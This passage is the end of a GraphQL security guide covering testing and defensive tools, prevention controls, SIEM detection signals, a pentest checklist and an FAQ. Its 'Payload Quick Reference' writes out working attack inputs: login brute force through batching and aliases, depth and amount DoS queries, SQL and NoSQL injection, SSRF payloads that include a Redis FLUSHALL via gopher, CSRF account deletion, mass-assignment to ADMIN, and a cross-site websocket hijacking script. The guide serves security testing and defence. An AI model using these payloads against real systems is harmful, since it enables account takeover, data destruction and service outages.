| **graphql-cop** (dolevf) | Security auditor — introspection, batching, DoS, info disclosure checks |
| **graphql-threat-matrix** | Research matrix comparing engines across security features |
| **GraphCrawler** | Automated testing toolkit |

### Defensive / SAST

| Tool | Purpose |
| --- | --- |
| **graphql-depth-limit** (JS) | Depth cap validation rule |
| **graphql-cost-analysis** / **graphql-validation-complexity** | Cost caps |
| **MaxQueryDepthInstrumentation** / **MaxQueryComplexityInstrumentation** (graphql-java) | Built-in depth and complexity limiters |
| **Shapeshifter** | Disables did-you-mean suggestions |
| **NoIntrospection** validation rule | Blocks `__schema`/`__type` selections |
| **StackHawk** | DAST with GraphQL awareness |
| **Vespasian** | Runtime analysis claiming to see what SAST cannot — GraphQL among other frameworks |

* * *

## 16\. Detection & Prevention

### Design-time

- Treat every resolver as an authorization boundary. Write a helper like `assertCanRead(ctx, obj)` and call it unconditionally in every resolver that returns sensitive data.
- Prefer input objects with explicit allowlists over free-form JSON string arguments.
- Use scalars and enums aggressively. Custom scalars (`EmailAddress`, `URL`, `UUID`) give you a single place to validate.
- Keep the schema minimal — don’t expose fields you don’t intend clients to use.
- Separate internal and external schemas. Do not let an admin-only type bleed into the public one via a shared interface.
- Pin GraphQL engine versions; subscribe to CVE feeds for your engine.

### Build-time

- Lint the schema. `graphql-schema-linter` catches naming and type issues; custom rules can require an `@auth` directive on every mutation.
- Snapshot the schema and fail CI on changes unless explicitly acknowledged (catches accidental exposure).
- Run SAST that understands GraphQL resolver → sink flow.

### Runtime

| Control | Notes |
| --- | --- |
| **Introspection off in prod** | `NO_INTROSPECTION_FIELD_VISIBILITY` (Java), `NoIntrospection` rule (JS), `introspection:false` (Apollo v4) |
| **Suggestions off** | Shapeshifter or custom didYouMean override |
| **Errors masked** | `debug:false`, `includeStacktraceInErrorResponses:false`, custom error formatter |
| **Depth limit** | e.g. max depth 10 |
| **Amount limit** | per-list `first`/`last` argument max |
| **Cost budget** | query cost analysis with a per-user cost quota |
| **Rate limit** | per-IP **and** per-user, counted per-operation not per-HTTP |
| **Batch cap** | max N operations per batch; disable for sensitive mutations |
| **Alias cap** | max N aliases per field, or disable aliases for sensitive mutations |
| **Timeouts** | application-level resolver timeout + infra-level request timeout |
| **CSRF prevention** | require custom header, reject `application/x-www-form-urlencoded`, validate Origin |
| **CORS** | do not `Access-Control-Allow-Origin:*` with credentials |
| **GraphiQL / Playground off** | in prod |
| **Persisted queries only** | accept only documents whose hash is in the allowlist |
| **Per-event subscription authZ** | re-check ownership on every push, not only at subscribe time |
| **WS Origin allowlist** | validate at upgrade |

### Detection signals (log / SIEM)

- HTTP requests with body size > 20 KB targeting `/graphql`.
- POSTs to `/graphql` that return many errors (schema probing).
- `__schema` or `IntrospectionQuery` in request body from non-dev IPs.
- `Did you mean` in response body (suggests fuzzing is working).
- Batch arrays of length > 5.
- Alias count > 20 on a login or OTP mutation.
- Subscription `connectionParams` missing auth.
- Repeated `Cannot query field` errors from a single actor.
- Repeated `Argument ... is required` and `Expected type` errors — Clairvoyance in action.
- Unusually nested `ofType{ofType{...}}` introspection.

### Test checklist

01. Identify the endpoint; confirm `__typename` probe.
02. Fingerprint the engine (graphw00f or InQL).
03. Attempt introspection; if blocked, try bypass encodings.
04. Recover schema via Clairvoyance / error oracles if needed.
05. Enumerate every query and mutation root field.
06. For each ID argument, test IDOR / BOLA.
07. For each mutation, diff input shape against any leaked client form — look for mass-assignment candidates.
08. Test every injection class on string arguments.
09. Probe batching (JSON-array + aliases + query-name) against auth, OTP, coupon flows.
10. Probe depth, amount, alias, directive DoS against a non-prod target.
11. Probe CSRF (GET + urlencoded).
12. If subscriptions exist, probe CSWSH and per-event authZ.
13. Verify error verbosity.
14. Verify rate-limit counts per operation.

* * *

## 17\. Payload Quick Reference

### Existence probes

```graphql
{ __typename }
query { __typename }
query{__schema{queryType{name}}}
```

### One-shot introspection (inline)

```graphql
{__schema{queryType{name}mutationType{name}subscriptionType{name}types{kind name fields{name args{name type{name kind ofType{name kind}}}}}}}
```

### Introspection-off bypasses

```graphql
query{__schema
{queryType{name}}}
```

```fallback
GET /graphql?query={__schema{types{name}}}
POST /graphql  Content-Type: application/x-www-form-urlencoded
query=%7B__schema%7Btypes%7Bname%7D%7D%7D
```

```gdscript3
wss://target/graphql  (subprotocol: graphql-ws)
{"type":"GQL.START","id":"1","payload":{"query":"{__schema{types{name}}}"}}
```

### Single type inspection

```graphql
{ __type(name:"User"){ name fields{ name type{ name kind ofType{ name kind } } } } }
```

### Empty-string dump

```graphql
{ users(search:"") { id email role } }
```

### Alias batching brute force

```graphql
mutation {
  a1:login(u:"bob",p:"0000"){token}
  a2:login(u:"bob",p:"0001"){token}
  a3:login(u:"bob",p:"0002"){token}
  ## ... up to thousands
}
```

### JSON-array batching

```json
[
  {"query":"mutation{login(u:\"bob\",p:\"0000\"){token}}"},
  {"query":"mutation{login(u:\"bob\",p:\"0001\"){token}}"}
]
```

### Depth DoS

```graphql
query {
  album(id:1){songs{album{songs{album{songs{album{songs{name}}}}}}}}
}
```

### Amount DoS

```graphql
{ users(first:99999999){ posts(first:99999999){ comments(first:99999999){ body } } } }
```

### Directive overload DoS

```graphql
query { __typename @skip(if:true) @skip(if:true) @skip(if:true) @skip(if:true) }
```

(Repeat the directive hundreds/thousands of times.)

### CSRF probes

```fallback
GET /graphql?query=query+%7B+a+%7D

POST /graphql
Content-Type: application/x-www-form-urlencoded

query=mutation+%7B+deleteAccount+%7D
```

### SQL injection smoke test

```graphql
{ bacon(id:"1'") { id } }
{ bacon(id:"1) OR 1=1--") { id } }
{ bacon(id:"1';SELECT pg_sleep(10);--") { id } }
```

### NoSQL injection

```graphql
{ users(filter:"{\"$where\":\"sleep(5000)\"}") { id } }
{ users(search:"{\"email\":{\"$regex\":\".*\"}}") { id email } }
```

### SSRF in URL-taking field

```graphql
mutation { importAvatar(url:"http://169.254.169.254/latest/meta-data/") { ok } }
mutation { registerWebhook(url:"http://127.0.0.1:8500/v1/kv/?recurse") { id } }
mutation { createPreview(url:"gopher://127.0.0.1:6379/_FLUSHALL") { id } }
```

### Mass-assignment smoke

```graphql
mutation { registerAccount(email:"x@x",password:"x",role:"ADMIN",isStaff:true,tenantId:1){ user{ role } } }
```

### Subscription probe (CSWSH)

```js
const ws = new WebSocket("wss://victim/graphql","graphql-transport-ws");
ws.onopen = () => ws.send(JSON.stringify({type:"connection_init",payload:{}}));
ws.onmessage = e => {
  const m = JSON.parse(e.data);
  if (m.type === "connection_ack") {
    ws.send(JSON.stringify({
      id:"1", type:"subscribe",
      payload:{ query:"subscription{ adminActivity{ id actor action } }" }
    }));
  } else { console.log(m); }
};
```

### Useful error-based discovery triggers

```graphql
{ thisdefinitelydoesnotexist }          # suggestion leak
{ user(id:"abc") }                      # type mismatch — reveals Int vs ID
{ user }                                # "Argument required" — reveals arg name
query @deprecated { __typename }        # engine fingerprint
{ __schema{__typename} }                # blocked-word bypass via newline/comment
```

## References

- [OWASP GraphQL Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html)
- [PortSwigger Web Security Academy — GraphQL API vulnerabilities](https://portswigger.net/web-security/graphql)

* * *

**Sources:** HackTricks, OWASP, Assetnote (BatchQL), Doyensec (InQL, Security Overview), YesWeHack, PortSwigger labs, PayloadsAllTheThings, Escape Technologies, Wallarm, Apollo docs, graphql-java docs, graphql-cop, graphw00f, Clairvoyance, Vespasian, StackHawk, HackerOne disclosed reports (H1:489146 and others), Red Hat OpenShift / CVE-2024-50311, Directus CVE-2023-38503, Mercurius CVE-2023-22477, GitLab CVE-2023-0921, Altair CVE-2024-54147, graphql-java CVE-2024-40094, async-graphql CVE-2024-47614, WPGraphQL CVE-2023-23684, and bug-bounty writeups.

## Frequently asked questions

What is GraphQL and how is it different from REST?

GraphQL is a query language that exposes a single endpoint accepting typed queries, letting clients request exactly the fields they need. Unlike REST with its multiple fixed endpoints, one GraphQL request can fetch nested related data.

What is GraphQL introspection and why is it a security risk?

Introspection is a built-in feature that lets clients query the full schema, including types, fields, and mutations. Left enabled in production it hands attackers a complete map of the API attack surface.

How do you prevent GraphQL denial of service attacks?

Limit query depth and complexity, cap the amount of data returned, disable or throttle batching and aliases, and enforce timeouts, since deeply nested or batched queries can exhaust server resources.

What are BOLA and BFLA in GraphQL?

BOLA (broken object level authorization) and BFLA (broken function level authorization) are access control flaws where resolvers fail to check whether a user may access a specific object or operation, enabling IDOR-style data exposure.